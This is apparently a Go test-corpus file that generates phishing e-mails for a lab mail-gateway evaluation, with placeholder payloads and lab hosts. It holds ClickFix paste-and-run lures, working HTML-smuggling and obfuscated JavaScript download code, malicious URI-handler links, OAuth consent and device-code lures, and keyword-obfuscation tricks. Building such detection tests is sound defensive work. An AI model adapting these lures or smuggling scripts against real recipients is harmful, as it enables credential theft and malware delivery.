package attacks

import (
	"encoding/base64"
	"fmt"
	"strings"
)

// Sample is one test message and what is expected of the gateway.
type Sample struct {
	ID        string // file name without .eml; also the order of the matrix
	Technique string
	Variant   string
	Legit     bool // a legitimate look-alike rather than an attack
	// Min is the weakest acceptable end-to-end outcome: "accept" (delivered
	// untagged; for legitimate mail it is also the strongest), "tag" or
	// "quarantine".
	Min string
	// Sender is the lab host that sends it: "attacker" (mail.evil.test),
	// "partner" (mail.partner.test, passes SPF and DMARC for partner.test),
	// "trusted" (the same host sending as lumenid.test, a trusted domain of
	// the lab: passes SPF and DMARC for it) or "internal" (submission on
	// port 587 as a corp.test user).
	Sender string
	// Wording marks attacks whose only evidence is what the text says;
	// static rules are not expected to catch them, the LLM stage is.
	Wording bool
	// Lang is the language of the text for the multilingual set (ru, zh,
	// uk); empty for the original English samples.
	Lang string
	// HeldOut marks multilingual samples written after the phrase packs
	// were frozen (heldout.go): their static results are the untuned ones.
	HeldOut bool
	build   func(b *builder) []byte
}

// Language is Lang with "en" for the original samples.
func (s Sample) Language() string {
	if s.Lang == "" {
		return "en"
	}
	return s.Lang
}

// Set is "en" for the original samples, "tuned" for the multilingual
// samples the phrase packs were written with in view, "heldout" for the
// ones written after.
func (s Sample) Set() string {
	switch {
	case s.Lang == "":
		return "en"
	case s.HeldOut:
		return "heldout"
	}
	return "tuned"
}

// Bytes is the message as written to samples/<ID>.eml (LF line ends).
func (s Sample) Bytes() []byte { return s.build(&builder{}) }

const alice = "alice@corp.test"

// Inert placeholders used across samples.
var (
	winCmd      = `powershell -NoProfile -Command "Write-Output '` + Marker + `'"`
	macCmd      = `/bin/bash -c "echo ` + Marker + `"`
	payloadText = Marker + " smuggled file placeholder\n"
	payloadB64  = base64.StdEncoding.EncodeToString([]byte(payloadText))
	phishURL    = "https://secure-docs.evil.test/session/verify"
	phoneFake   = "+1 (555) 010-0147"
)

func byteArray(s string) string {
	parts := make([]string, len(s))
	for i := range len(s) {
		parts[i] = fmt.Sprint(s[i])
	}
	return strings.Join(parts, ",")
}

// All returns every sample in matrix order: the English set, then the
// multilingual one.
func All() []Sample {
	out := append([]Sample{}, samples...)
	out = append(out, i18nSamples...)
	return append(out, heldOutSamples...)
}

// English returns the original samples, the ones manifest.tsv lists and
// `make lab-attacks` sends.
func English() []Sample { return samples }

// Multilingual returns the samples of manifest-i18n.tsv.
func Multilingual() []Sample {
	return append(append([]Sample{}, i18nSamples...), heldOutSamples...)
}

var samples = []Sample{
	// --- ClickFix: paste-and-run instructions --------------------------------
	{ID: "cf-1-body-winr", Technique: "ClickFix", Variant: "Win+R and paste instructions in a plain-text body",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Corp IT Security <security@evil.test>", alice, "Action needed: verify you are human to keep mailbox access", nil, text(`Hello,

Our security system could not verify your session. To verify you are human
and restore access, complete the three steps below:

  1. Press the Windows key + R on your keyboard.
  2. Press CTRL + V to paste the verification code (it is already copied).
  3. Press Enter.

If the window does not open, paste this into the Run box manually:

  `+winCmd+`

Thank you,
IT Security`))
		}},
	{ID: "cf-2-html-fix-display", Technique: "ClickFix", Variant: "fake 'fix the display error' page in an HTML body, Win+X terminal",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Document Services <docs@evil.test>", alice, "Shared document: Q4 bonus plan (preview failed)", nil, html(`<html><body style="font-family:Segoe UI,sans-serif">
<div style="border:1px solid #ccc;padding:20px;max-width:560px">
<h2>The document could not be displayed</h2>
<p>A display error prevents the preview of <b>Q4_bonus_plan.docx</b>. To fix the display error:</p>
<ol>
<li>Right-click the Start button (or press <b>Win + X</b>) and open <b>Terminal (Admin)</b>.</li>
<li>Paste the fix command with <b>Ctrl + V</b> and press <b>Enter</b>:</li>
</ol>
<pre style="background:#f4f4f4;padding:8px">`+winCmd+`</pre>
<p>The preview will reload automatically.</p>
</div></body></html>`))
		}},
	{ID: "cf-3-mac-terminal", Technique: "ClickFix", Variant: "macOS variant: open Terminal, paste, human verification wording",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Verification Center <verify@evil.test>", alice, "Complete the CAPTCHA to view your voice message", nil, html(`<html><body>
<p><b>I'm not a robot</b> - verification step 2 of 2</p>
<p>To verify you are human, open <b>Terminal</b> (Cmd + Space, type Terminal), paste the line below with <b>Cmd + V</b> and press Return.</p>
<pre>`+macCmd+`</pre>
<p>Your voice message (0:42) will then play.</p></body></html>`))
		}},
	{ID: "cf-4-html-attachment-clipboard", Technique: "ClickFix", Variant: "HTML attachment: fake CAPTCHA button whose script copies the command to the clipboard",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			page := `<!DOCTYPE html><html><head><title>Security check</title></head><body>
<div class="captcha"><input type="checkbox" id="c" onclick="verify()"> <label for="c">I'm not a robot</label></div>
<div id="steps" style="display:none">
<p>Verification steps:</p>
<p>1. Press Windows + R</p><p>2. Press CTRL + V</p><p>3. Press Enter</p></div>
<script>
function verify() {
  navigator.clipboard.writeText("` + strings.ReplaceAll(winCmd, `"`, `\"`) + `  # I am not a robot - reCAPTCHA ID 4471");
  document.getElementById("steps").style.display = "block";
}
</script></body></html>`
			return message("Payroll <payroll@evil.test>", alice, "Payslip December - secure view", nil, b.multipart("mixed",
				text("Your December payslip is attached. Open the secure view and complete the security check."),
				attach("Payslip_December.html", "text/html", []byte(page))))
		}},
	{ID: "cf-5-image-only", Technique: "ClickFix", Variant: "image-only message: the instructions are in a picture, no text",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			img := textPNG("Verify you are human", "", "1. Press Windows + R", "2. Press CTRL + V", "3. Press Enter", "", "Verification ID: 4471")
			return message("Cloud Verify <noreply@evil.test>", alice, "Verification required", nil, b.multipart("related",
				html(`<html><body><img src="cid:captcha1" alt=""></body></html>`),
				inline("captcha1", "image/png", img)))
		}},

	// --- HTML smuggling --------------------------------------------------------
	{ID: "hs-1-blob-base64", Technique: "HTML smuggling", Variant: "HTML attachment: base64 payload, atob, Blob, createObjectURL, download clicked by script",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			page := `<!DOCTYPE html><html><body><p>Loading your document, please wait...</p>
<script>
var data = "` + payloadB64 + `";
var bin = atob(data);
var bytes = new Uint8Array(bin.length);
for (var i = 0; i < bin.length; i++) { bytes[i] = bin.charCodeAt(i); }
var blob = new Blob([bytes], {type: "application/octet-stream"});
var a = document.createElement("a");
a.href = window.URL.createObjectURL(blob);
a.download = "Remittance_0412.iso";
document.body.appendChild(a);
a.click();
</script></body></html>`
			return message("Accounts Payable <ap@evil.test>", alice, "Remittance advice 0412", nil, b.multipart("mixed",
				text("Please find the remittance advice attached."),
				attach("Remittance_0412.html", "text/html", []byte(page))))
		}},
	{ID: "hs-2-byte-array", Technique: "HTML smuggling", Variant: "payload as a byte array, msSaveOrOpenBlob fallback",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			page := `<html><body onload="go()"><h3>Secure fax viewer</h3>
<script>
function go() {
  var p = new Uint8Array([` + byteArray(payloadText) + `]);
  var f = new Blob([p], {type: "application/zip"});
  if (window.navigator.msSaveOrOpenBlob) { window.navigator.msSaveOrOpenBlob(f, "Fax_7731.zip"); return; }
  var l = document.createElement("a");
  l.href = URL.createObjectURL(f); l.setAttribute("download", "Fax_7731.zip"); l.click();
}
</script></body></html>`
			return message("eFax <fax@evil.test>", alice, "New fax received (3 pages)", nil, b.multipart("mixed",
				text("You have received a new fax. Open the attachment to view it."),
				attach("Fax_7731.htm", "application/octet-stream", []byte(page))))
		}},
	{ID: "hs-3-obfuscated", Technique: "HTML smuggling", Variant: "obfuscated script: split strings, atob in pieces, bracket calls, Function constructor",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			half := len(payloadB64) / 2
			page := `<html><body><script>
var w = window, k1 = "at", k2 = "ob";
var p1 = "` + payloadB64[:half] + `", p2 = "` + payloadB64[half:] + `";
var d = w[k1 + k2](p1 + p2);
var u = new w["Uint8" + "Array"](d.length); for (var i = 0; i < d.length; i++) u[i] = d["char" + "CodeAt"](i);
var B = w["Bl" + "ob"], b = new B([u]);
var h = w["U" + "RL"]["crea" + "teObje" + "ctURL"](b);
var e = document["create" + "Element"]("a"); e["hr" + "ef"] = h; e["down" + "load"] = "\x49\x6e\x76\x6f\x69\x63\x65\x2e\x7a\x69\x70";
new Function("e", "e.cl" + "ick()")(e);
</script></body></html>`
			return message("Billing <billing@evil.test>", alice, "Invoice INV-30418 overdue", nil, b.multipart("mixed",
				text("Invoice INV-30418 is attached."),
				attach("INV-30418.html", "text/html", []byte(page))))
		}},
	{ID: "hs-4-svg-script", Technique: "HTML smuggling", Variant: "SVG attachment with an embedded script that builds and opens a blob",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			svg := `<?xml version="1.0" encoding="UTF-8"?>
<svg xmlns="http://www.w3.org/2000/svg" width="400" height="120">
<rect width="400" height="120" fill="#eef"/><text x="20" y="60">Voice message 00:37 - click to play</text>
<script type="text/javascript"><![CDATA[
var b = new Blob([atob("` + payloadB64 + `")], {type: "text/html"});
window.location.href = URL.createObjectURL(b);
]]></script>
</svg>`
			return message("Voicemail <voicemail@evil.test>", alice, "Voice message from +1 555 010 0178", nil, b.multipart("mixed",
				text("You have a new voice message. Play the attached recording."),
				attach("VM_0037.svg", "image/svg+xml", []byte(svg))))
		}},
	{ID: "hs-5-svg-onload", Technique: "HTML smuggling", Variant: "SVG attachment whose onload handler redirects to a credential page",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			svg := `<svg xmlns="http://www.w3.org/2000/svg" onload="window.location='` + phishURL + `?u=alice'"><text x="10" y="20">Loading document...</text></svg>`
			return message("SharePoint Online <share@evil.test>", alice, "Alice, a file was shared with you", nil, b.multipart("mixed",
				text("A file was shared with you. Open the attachment to view it."),
				attach("Shared_File.svg", "image/svg+xml", []byte(svg))))
		}},
	{ID: "hs-6-meta-refresh", Technique: "HTML smuggling", Variant: "HTML attachment that only redirects with a meta refresh",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			page := `<html><head><meta http-equiv="refresh" content="0; url=` + phishURL + `"></head><body>Redirecting...</body></html>`
			return message("DocuSign Service <sign@evil.test>", alice, "Please review and sign: Contract 2026-114", nil, b.multipart("mixed",
				text("Your document is ready. Open the attached file to review and sign."),
				attach("Contract_2026-114.html", "text/html", []byte(page))))
		}},
	{ID: "hs-7-js-redirect", Technique: "HTML smuggling", Variant: "HTML attachment that only redirects by script (location.replace)",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			page := `<html><body><script>window.location.replace("` + phishURL + `#alice@corp.test");</script></body></html>`
			return message("HR Department <hr@evil.test>", alice, "Updated holiday policy 2027", nil, b.multipart("mixed",
				text("Please read the updated holiday policy attached."),
				attach("Holiday_Policy_2027.htm", "text/html", []byte(page))))
		}},
	{ID: "hs-8-data-download", Technique: "HTML smuggling", Variant: "HTML attachment with a data: link and download attribute, no script",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			page := `<html><body><p>Your statement is ready.</p><a href="data:application/octet-stream;base64,` + payloadB64 + `" download="Statement_Dec.zip">Download statement</a></body></html>`
			return message("Bank Statements <statements@evil.test>", alice, "Your December statement", nil, b.multipart("mixed",
				text("Your statement is attached."),
				attach("Statement.html", "text/html", []byte(page))))
		}},

	// --- Callback phishing -----------------------------------------------------
	{ID: "cb-1-renewal-text", Technique: "Callback phishing", Variant: "subscription renewal with a phone number, no link, plain text",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message("SecureShield Billing <billing@evil.test>", alice, "Your SecureShield Total Protection has been renewed", nil, text(`Dear Customer,

Thank you for renewing your SecureShield Total Protection subscription.

  Order number:   SS-88310-2026
  Product:        Total Protection, 5 devices, 3 years
  Amount charged: USD 499.99
  Payment method: card on file

The amount will appear on your statement within 24 hours. If you did not
authorize this purchase or wish to cancel and receive a full refund, call our
billing department at `+phoneFake+` (Mon-Sat, 8am-8pm).

SecureShield Billing Team`))
		}},
	{ID: "cb-2-invoice-html", Technique: "Callback phishing", Variant: "HTML order confirmation table, phone number to dispute the charge",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message("Order Desk <orders@evil.test>", alice, "Order confirmation #77120-4", nil, html(`<html><body>
<h2>Thank you for your order</h2>
<table border="1" cellpadding="4"><tr><th>Item</th><th>Qty</th><th>Price</th></tr>
<tr><td>Laptop Pro 16, 1 TB</td><td>1</td><td>$1,849.00</td></tr>
<tr><td>Express shipping</td><td>1</td><td>$39.00</td></tr>
<tr><td colspan="2"><b>Total charged</b></td><td><b>$1,888.00</b></td></tr></table>
<p>Not your order? To cancel and stop the payment, contact our fraud department immediately at <b>`+phoneFake+`</b>.</p>
</body></html>`))
		}},
	{ID: "cb-3-pdf-invoice", Technique: "Callback phishing", Variant: "short body, the invoice and phone number are in a PDF",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			pdf := pdfDoc{lines: []string{"INVOICE SS-88311", "SecureShield Total Protection - 3 years", "Amount charged: USD 499.99",
				"If you did not authorize this charge, call " + phoneFake + " to cancel."}}.bytes()
			return message("SecureShield <billing@evil.test>", alice, "Invoice SS-88311", nil, b.multipart("mixed",
				text("Your invoice is attached."),
				attach("Invoice_SS-88311.pdf", "application/pdf", pdf)))
		}},

	// --- Abuse of legitimate services and hosts --------------------------------
	{ID: "ls-1-file-sharing", Technique: "Legitimate services", Variant: "link to a real file-sharing / form service domain",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message("Finance Team <finance@evil.test>", alice, "Q4 budget document shared with you", nil, html(`<html><body>
<p>Hi Alice,</p><p>The Q4 budget review document has been shared with you. Review it and confirm your department figures by Friday.</p>
<p><a href="https://docs.google.com/forms/d/e/1FAIpQLSf-SCALEMAIL-LAB-EXAMPLE/viewform">Open the shared document</a></p>
<p>Finance Team</p></body></html>`))
		}},
	{ID: "ls-2-open-redirect", Technique: "Legitimate services", Variant: "open-redirect style link through a well-known domain",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Corp Benefits <benefits@evil.test>", alice, "Open enrollment closes today", nil, html(`<html><body>
<p>Open enrollment for 2027 benefits closes today. Review your selections:</p>
<p><a href="https://www.google.com/url?q=https%3A%2F%2Fbenefits-portal.evil.test%2Fenroll&amp;sa=D&amp;usg=AOvVaw0SCALEMAIL">Review my benefits</a></p>
</body></html>`))
		}},
	{ID: "ls-3-ip-host", Technique: "Legitimate services", Variant: "link whose host is a bare IP address",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Mail Administrator <admin@evil.test>", alice, "Mailbox storage almost full", nil, html(`<html><body>
<p>Your mailbox has reached 98% of its quota. Increase your storage here:</p>
<p><a href="http://198.51.100.23/owa/quota/upgrade.php">Upgrade storage</a></p></body></html>`))
		}},
	{ID: "ls-4-lookalike-new", Technique: "Legitimate services", Variant: "link to a brand-new look-alike of our domain under an abused TLD",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Corp SSO <sso@evil.test>", alice, "Single sign-on certificate renewal", nil, html(`<html><body>
<p>The single sign-on certificate of your account must be renewed. Sign in to continue:</p>
<p><a href="https://corp-test-sso.top/login">Renew now</a></p></body></html>`))
		}},

	// --- Dangerous URI schemes and paths ----------------------------------------
	{ID: "sc-1-data-uri", Technique: "Dangerous URI scheme", Variant: "data:text/html link",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			doc := base64.StdEncoding.EncodeToString([]byte("<p>" + Marker + "</p>"))
			return message("Payments <payments@evil.test>", alice, "Payment receipt", nil, html(`<html><body>
<p>Your payment receipt is ready.</p><p><a href="data:text/html;base64,`+doc+`">View receipt</a></p></body></html>`))
		}},
	{ID: "sc-2-javascript", Technique: "Dangerous URI scheme", Variant: "javascript: link",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Support <support@evil.test>", alice, "Ticket 55120 updated", nil, html(`<html><body>
<p>Your support ticket was updated.</p><p><a href="javascript:document.title='`+Marker+`'">Open ticket</a></p></body></html>`))
		}},
	{ID: "sc-3-file-unc-webdav", Technique: "Dangerous URI scheme", Variant: "file:// and UNC/WebDAV paths to an outside host",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("Scanner <scanner@evil.test>", alice, "Scanned document ready", nil, html(`<html><body>
<p>Your scanned document is ready on the file server:</p>
<p><a href="file://198.51.100.40/scans/Scan_0412.pdf.lnk">Scan_0412.pdf</a></p>
<p>Alternative location: <a href="\\files.evil.test@SSL\DavWWWRoot\scans\Scan_0412.lnk">\\files.evil.test\scans</a></p>
</body></html>`))
		}},
	{ID: "sc-4-search-ms", Technique: "Dangerous URI scheme", Variant: "search-ms: link that opens a remote WebDAV folder in Explorer",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("HR Documents <hr@evil.test>", alice, "Your 2027 contract documents", nil, html(`<html><body>
<p>Your contract documents are in the HR folder.</p>
<p><a href="search-ms:query=contract&amp;crumb=location:%5C%5Cfiles.evil.test@SSL%5CDavWWWRoot%5Chr&amp;displayname=Downloads">Open contract folder</a></p>
</body></html>`))
		}},
	{ID: "sc-5-ms-handlers", Technique: "Dangerous URI scheme", Variant: "ms-msdt: and ms-word: protocol handler links",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			return message("IT Support <it@evil.test>", alice, "Outlook diagnostics required", nil, html(`<html><body>
<p>Run the Outlook diagnostics to fix your mailbox:</p>
<p><a href="ms-msdt:/id PCWDiagnostic /skip force /param &quot;IT_SelectProgram=NotListed&quot;">Run diagnostics</a></p>
<p>Then open the report: <a href="ms-word:ofe|u|https://files.evil.test/report.docx">Diagnostics report</a></p>
</body></html>`))
		}},

	// --- Container and shortcut attachments ------------------------------------
	{ID: "ct-1-iso", Technique: "Container attachment", Variant: "ISO disk image",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			iso := make([]byte, 34816)
			copy(iso[32769:], "CD001\x01")
			copy(iso[32808:], "INVOICE")
			return message("Accounts <accounts@evil.test>", alice, "Invoice and shipping documents", nil, b.multipart("mixed",
				text("Invoice and shipping documents are attached."),
				attach("Invoice_Docs.iso", "application/octet-stream", iso)))
		}},
	{ID: "ct-2-vhd", Technique: "Container attachment", Variant: "VHD virtual disk",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			vhd := append([]byte("conectix"), make([]byte, 504)...)
			return message("Logistics <logistics@evil.test>", alice, "Customs declaration", nil, b.multipart("mixed",
				text("Please check the customs declaration attached."),
				attach("Customs_Declaration.vhd", "application/octet-stream", vhd)))
		}},
	{ID: "ct-3-lnk", Technique: "Container attachment", Variant: "Windows shortcut (LNK) named like a document",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			lnk := []byte("L\x00\x00\x00\x01\x14\x02\x00\x00\x00\x00\x00\xc0\x00\x00\x00\x00\x00\x00F")
			lnk = append(lnk, make([]byte, 56)...)
			return message("Legal <legal@evil.test>", alice, "Signed NDA", nil, b.multipart("mixed",
				text("The signed NDA is attached."),
				attach("Signed_NDA.pdf.lnk", "application/octet-stream", lnk)))
		}},
	{ID: "ct-4-onenote", Technique: "Container attachment", Variant: "OneNote notebook section",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			one := []byte("\xe4\x52\x5c\x7b\x8c\xd8\xa7\x4d\xae\xb1\x53\x78\xd0\x29\x96\xd3")
			one = append(one, []byte(" Double-click to view the document. "+Marker)...)
			return message("Procurement <procurement@evil.test>", alice, "Purchase order PO-5521", nil, b.multipart("mixed",
				text("Purchase order PO-5521 is attached as a OneNote page."),
				attach("PO-5521.one", "application/octet-stream", one)))
		}},
	{ID: "ct-5-chm", Technique: "Container attachment", Variant: "compiled HTML help (CHM)",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			chm := append([]byte("ITSF\x03\x00\x00\x00\x60\x00\x00\x00"), make([]byte, 84)...)
			return message("Tax Office <tax@evil.test>", alice, "Tax refund instructions", nil, b.multipart("mixed",
				text("Instructions for your tax refund are attached."),
				attach("Refund_Instructions.chm", "application/octet-stream", chm)))
		}},
	{ID: "ct-6-zip-script", Technique: "Container attachment", Variant: "ZIP with a JavaScript file named like a PDF",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			z := zipOf("Invoice_0412.pdf.js", `WScript.Echo("`+Marker+`");`)
			return message("Accounts <accounts@evil.test>", alice, "Invoice 0412", nil, b.multipart("mixed",
				text("Invoice 0412 is attached."),
				attach("Invoice_0412.zip", "application/zip", z)))
		}},
	{ID: "ct-7-zip-lnk", Technique: "Container attachment", Variant: "ZIP with a shortcut and a decoy document",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			z := zipOf("Report/Readme.txt", "See the report.", "Report/Q4_Report.lnk", "L\x00\x00\x00\x01\x14\x02\x00 "+Marker)
			return message("Analyst <analyst@evil.test>", alice, "Q4 report", nil, b.multipart("mixed",
				text("The Q4 report is attached."),
				attach("Q4_Report.zip", "application/zip", z)))
		}},
	{ID: "ct-8-zip-password", Technique: "Container attachment", Variant: "password-protected ZIP with the password in the body",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			z := encryptedZip("Invoice_0412.pdf", Marker)
			return message("Accounts <accounts@evil.test>", alice, "Confidential: invoice 0412", nil, b.multipart("mixed",
				text("For security the attached archive is protected.\n\nPassword: 7781\n\nPlease process today."),
				attach("Invoice_0412.zip", "application/zip", z)))
		}},

	// --- Calendar invitations and PDFs -----------------------------------------
	{ID: "cal-1-ics-link", Technique: "Calendar / PDF", Variant: "ICS invitation with a credential link in the description",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			ics := "BEGIN:VCALENDAR\nVERSION:2.0\nPRODID:-//Lab//Invite//EN\nMETHOD:REQUEST\nBEGIN:VEVENT\nUID:mg-lab-cal-1@evil.test\n" +
				"DTSTART:20261208T100000Z\nDTEND:20261208T103000Z\nSUMMARY:Mandatory: payroll system migration\n" +
				"DESCRIPTION:All staff must re-verify their payroll account before the meeting.\\nVerify your account here: https://payroll-verify.evil.test/corp/\n login?session=8812\\nFailure to comply will delay your salary.\n" +
				"ORGANIZER;CN=Payroll:mailto:payroll@evil.test\nATTENDEE:mailto:alice@corp.test\nEND:VEVENT\nEND:VCALENDAR\n"
			return message("Payroll <payroll@evil.test>", alice, "Invitation: Mandatory payroll system migration", nil, b.multipart("mixed",
				text("You have been invited to: Mandatory payroll system migration."),
				calendar(ics)))
		}},
	{ID: "pdf-1-link-only", Technique: "Calendar / PDF", Variant: "PDF whose only content is a link annotation",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			pdf := pdfDoc{lines: []string{"Secure document", "Click here to view the protected document."}, links: []string{phishURL}}.bytes()
			return message("Secure Docs <docs@evil.test>", alice, "Protected document", nil, b.multipart("mixed",
				text("A protected document was sent to you. Open the attached PDF."),
				attach("Protected_Document.pdf", "application/pdf", pdf)))
		}},
	{ID: "pdf-2-link-objstm", Technique: "Calendar / PDF", Variant: "PDF link annotation inside a compressed object stream",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			pdf := pdfDoc{lines: []string{"Payment notice", "Open the payment portal to confirm."}, links: []string{"https://pay-confirm.evil.test/notice"}, objStm: true}.bytes()
			return message("Payments <payments@evil.test>", alice, "Payment notice", nil, b.multipart("mixed",
				text("Payment notice attached."),
				attach("Payment_Notice.pdf", "application/pdf", pdf)))
		}},
	{ID: "pdf-3-qr", Technique: "Calendar / PDF", Variant: "PDF that contains only a QR code image",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			pdf := pdfDoc{lines: []string{"Scan with your phone to re-activate multi-factor authentication."}, qrJPEG: jpegOf(qrGray("https://mfa-reset.evil.test/m/8812"))}.bytes()
			return message("IT Service Desk <servicedesk@evil.test>", alice, "MFA re-activation required", nil, b.multipart("mixed",
				text("Your multi-factor authentication must be re-activated. See the attached PDF."),
				attach("MFA_Reactivation.pdf", "application/pdf", pdf)))
		}},

	// --- Device-code and consent phishing --------------------------------------
	{ID: "dc-1-device-code", Technique: "Device code / consent", Variant: "enter a code at the real vendor device login page",
		Min: "tag", Sender: "attacker", Wording: true, build: func(b *builder) []byte {
			return message("Corp IT Service Desk <servicedesk@evil.test>", alice, "Board pack access: confirm your device", nil, text(`Hello Alice,

To keep access to the Q4 board pack on your new device, go to
https://microsoft.com/devicelogin and enter the code KXLM-QPTR.

The code is valid for 15 minutes. After you sign in, the documents will
synchronise automatically.

IT Service Desk`))
		}},
	{ID: "dc-2-consent", Technique: "Device code / consent", Variant: "approve an application: OAuth consent link with mail scopes and an outside redirect",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			u := "https://login.microsoftonline.com/common/oauth2/v2.0/authorize?client_id=00000000-1111-2222-3333-444444444444&amp;response_type=code&amp;redirect_uri=https%3A%2F%2Fmailbox-archive.evil.test%2Fcallback&amp;scope=Mail.ReadWrite%20Files.ReadWrite.All%20offline_access&amp;prompt=consent"
			return message("Mailbox Archive <archive@evil.test>", alice, "Approve Mailbox Archive Assistant", nil, html(`<html><body>
<p>Your mailbox is over its archive limit. Approve the <b>Mailbox Archive Assistant</b> application to move old mail automatically:</p>
<p><a href="`+u+`">Approve application</a></p></body></html>`))
		}},

	// --- Text obfuscation aimed at filters -------------------------------------
	{ID: "ob-1-zero-width", Technique: "Obfuscation", Variant: "zero-width characters inside the keywords",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			z := "\u200b"
			return message("Mail Admin <admin@evil.test>", alice, "Pass"+z+"word exp"+z+"ires today", nil, html(`<html><body>
<p>Your pass`+z+`word exp`+z+`ires today. Ver`+z+`ify your acc`+z+`ount with`+z+`in 24 hours to avoid suspen`+z+`sion:</p>
<p><a href="https://mail-verify.evil.test/owa">Keep my password</a></p></body></html>`))
		}},
	{ID: "ob-2-homoglyph", Technique: "Obfuscation", Variant: "Cyrillic look-alike letters inside English keywords",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			// Cyrillic а (U+0430), е (U+0435), о (U+043E), р (U+0440), с (U+0441).
			return message("Mail Admin <admin@evil.test>", alice, "Yоur pаsswоrd expirеs tоdаy", nil, html(`<html><body>
<p>Yоur pаsswоrd expirеs tоdаy. Vеrify yоur аccоunt within 24 hоurs tо аvоid suspеnsiоn:</p>
<p><a href="https://mail-verify.evil.test/owa">Keep my pаsswоrd</a></p></body></html>`))
		}},
	{ID: "ob-3-rtlo-filename", Technique: "Obfuscation", Variant: "right-to-left override in the attachment name",
		Min: "quarantine", Sender: "attacker", build: func(b *builder) []byte {
			return message("Photos <photos@evil.test>", alice, "Photos from the event", nil, b.multipart("mixed",
				text("Here are the photos from the event."),
				attach("Event_photo_\u202egpj.scr", "application/octet-stream", []byte("MZ\x90\x00 "+Marker))))
		}},
	{ID: "ob-4-entities", Technique: "Obfuscation", Variant: "body text written entirely as numeric HTML entities",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			lure := "Your password expires today. Verify your account within 24 hours to avoid suspension."
			var ent strings.Builder
			for _, r := range lure {
				fmt.Fprintf(&ent, "&#%d;", r)
			}
			return message("Mail Admin <admin@evil.test>", alice, "Mailbox notice", nil, html(`<html><body>
<p>`+ent.String()+`</p><p><a href="https://mail-verify.evil.test/owa">&#75;&#101;&#101;&#112;&#32;&#109;&#121;&#32;&#97;&#99;&#99;&#111;&#117;&#110;&#116;</a></p></body></html>`))
		}},
	{ID: "ob-5-padding", Technique: "Obfuscation", Variant: "short lure followed by a very long padding of benign text",
		Min: "tag", Sender: "attacker", build: func(b *builder) []byte {
			pad := strings.Repeat("The quarterly newsletter covers team events, the new cafeteria menu, parking changes and the summer schedule. ", 1500)
			return message("Mail Admin <admin@evil.test>", alice, "Mailbox notice", nil, html(`<html><body>
<p>Your password expires today. Verify your account within 24 hours: <a href="https://mail-verify.evil.test/owa">verify</a></p>
<p style="color:#ffffff">`+pad+`</p></body></html>`))
		}},

	// --- Thread hijacking --------------------------------------------------------
	{ID: "th-1-reply-link", Technique: "Thread hijacking", Variant: "reply from a compromised partner account quoting a real thread, new link",
		Min: "tag", Sender: "partner", Wording: true, build: func(b *builder) []byte {
			return message("Carol Partner <carol@partner.test>", alice, "Re: Q4 delivery schedule",
				[]string{"In-Reply-To: <q4-schedule-1@corp.test>", "References: <q4-schedule-1@corp.test>"}, text(`Hi Alice,

Sorry for the delay. The updated schedule and the revised price list are in
the document below, please review them before our call:

https://partner-docs.evil.test/share/Q4_schedule_rev2

Best regards,
Carol

On Thu, 3 Dec 2026 at 14:02, Alice Lab <alice@corp.test> wrote:
> Hi Carol,
> could you send the updated delivery schedule for Q4? We need it for the
> planning meeting on Monday.
> Thanks, Alice`))
		}},
	{ID: "th-2-reply-attachment", Technique: "Thread hijacking", Variant: "hijacked reply with an HTML attachment that redirects",
		Min: "tag", Sender: "partner", build: func(b *builder) []byte {
			page := `<html><head><meta http-equiv="refresh" content="0;url=https://partner-docs.evil.test/login"></head><body></body></html>`
			return message("Carol Partner <carol@partner.test>", alice, "Re: signed contract",
				[]string{"In-Reply-To: <contract-7@corp.test>", "References: <contract-7@corp.test>"}, b.multipart("mixed",
					text("Hi Alice,\n\nhere is the signed contract as discussed.\n\nCarol\n\n> Could you send the signed copy back?\n> Alice"),
					attach("Signed_Contract.html", "text/html", []byte(page))))
		}},

	// --- Malicious twins of the legitimate account e-mails (below) -------------
	{ID: "tw-1-reset-spoofed-corp", Technique: "Account e-mail twin", Variant: "the internal password reset, sent from outside with our own address (fails DMARC)",
